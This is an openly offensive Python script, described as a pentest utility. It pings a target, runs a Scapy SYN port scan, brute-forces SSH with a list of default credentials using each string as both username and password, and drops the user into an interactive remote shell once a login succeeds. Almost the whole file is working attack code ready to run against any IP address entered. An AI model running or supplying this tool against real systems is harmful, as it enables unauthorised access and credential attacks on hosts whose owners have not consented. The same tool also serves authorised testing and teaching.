#!/usr/bin/env python3
"""
Network Recon & SSH Brute-Force Tool
======================================
A penetration testing utility that:
  1. Checks if a target host is alive using ICMP ping
  2. Scans common TCP ports using SYN packets
  3. Attempts SSH brute-force if port 22 is open
  4. Opens an interactive SSH session on successful login

Usage:
    sudo python recon.py

Requirements:
    - Root/sudo privileges (required for raw packet crafting with Scapy)
    - See requirements.txt
"""

import socket
import time
import paramiko
from scapy.all import IP, ICMP, TCP, sr, sr1, send


# ─────────────────────────────────────────────
# STEP 1 — Host Discovery (ICMP Ping)
# ─────────────────────────────────────────────

target_ip = input("Enter target IP address: ").strip()

ping_packet = IP(dst=target_ip) / ICMP()

# Using sr() instead of sr1() so we get both answered and unanswered lists.
# sr1() always returns a result even on timeout, making it unreliable for host detection.
answered, unanswered = sr(ping_packet, timeout=2, verbose=0)

print("\nChecking if target is alive via ICMP ping...")

if answered:
    print("[+] Target is UP — proceeding to port scan.\n")
else:
    print("[-] Target appears to be DOWN or is blocking ICMP packets.\n")


# ─────────────────────────────────────────────
# STEP 2 — TCP SYN Port Scan
# ─────────────────────────────────────────────

# Most commonly targeted ports in real-world assessments
COMMON_PORTS = [20, 21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 8080]
open_ports = []

print("Scanning common TCP ports...")

for port in COMMON_PORTS:
    response = sr1(
        IP(dst=target_ip) / TCP(dport=port, flags="S"),
        timeout=1,
        verbose=0
    )

    if response and response.haslayer(TCP):
        # SYN-ACK (0x12) = port is open and accepting connections
        if response[TCP].flags == 0x12:
            open_ports.append(port)
            # Send RST to cleanly close the half-open connection
            # This avoids leaving "ghost" connections on the target
            send(IP(dst=target_ip) / TCP(dport=port, flags="R"), verbose=0)

print(f"[+] Open ports found: {open_ports}\n")


# ─────────────────────────────────────────────
# STEP 3 — SSH Brute-Force (if port 22 is open)
# ─────────────────────────────────────────────

connected = False  # Tracks whether we've successfully authenticated

if 22 in open_ports:
    print("[+] Port 22 (SSH) is open — starting credential brute-force...\n")

    # Common default credentials found on misconfigured Linux systems
    possible_keys = ['1234', 'kali', 'admin', 'linux', 'root', '0000']

    # Allow the user to append custom credentials before the attempt
    while True:
        suggestion = input("Add a custom password to try (or type 'nah' to skip): ").strip()
        if suggestion.lower() == 'nah':
            break
        if suggestion not in possible_keys:
            possible_keys.append(suggestion)

    try:
        ssh = paramiko.SSHClient()
        # Automatically accept unknown host keys (acceptable in lab/CTF environments)
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

        for key in possible_keys:
            try:
                # Attempt login using the same string as both username and password
                ssh.connect(hostname=target_ip, username=key, password=key, timeout=2)
                print(f"\n[+] SSH login successful!")
                print(f"    Username : {key}")
                print(f"    Password : {key}\n")
                connected = True
                break

            except paramiko.AuthenticationException:
                # Wrong credentials — try the next one
                print(f"[-] Failed with '{key}' — trying next...")

            except paramiko.SSHException as e:
                # SSH-level protocol error
                print(f"[!] SSH error with '{key}': {e}")

            except socket.timeout:
                # Server is taking too long to respond
                print(f"[!] Connection timed out with '{key}'")

            except socket.error as e:
                # Network-level error — no point continuing
                print(f"[!] Socket error: {e}")
                break

            except Exception as e:
                # Catch-all for unexpected errors
                print(f"[!] Unexpected error with '{key}': {e}")


        # ─────────────────────────────────────────────
        # STEP 4 — Interactive SSH Session
        # ─────────────────────────────────────────────

        if connected:
            channel = ssh.invoke_shell()  # Opens a pseudo-terminal for interactive use
            print("Interactive SSH session started. Type 'finish' to disconnect.\n")

            while True:
                command = input("ssh> ")

                if command.strip().lower() == 'finish':
                    print("Closing connection...")
                    break

                channel.send(command + '\n')
                time.sleep(2)  # Allow the server time to process and respond

                output = ""
                while channel.recv_ready():
                    # recv(65535) reads up to 65535 bytes; errors='ignore' handles unknown chars
                    output += channel.recv(65535).decode(errors='ignore')

                print(output)

        else:
            print("\n[-] Brute-force failed — no valid credentials found.")

        ssh.close()

    except Exception as e:
        print(f"[!] Fatal error during SSH phase: {e}")

else:
    print("[-] Port 22 is not open — skipping SSH phase.")
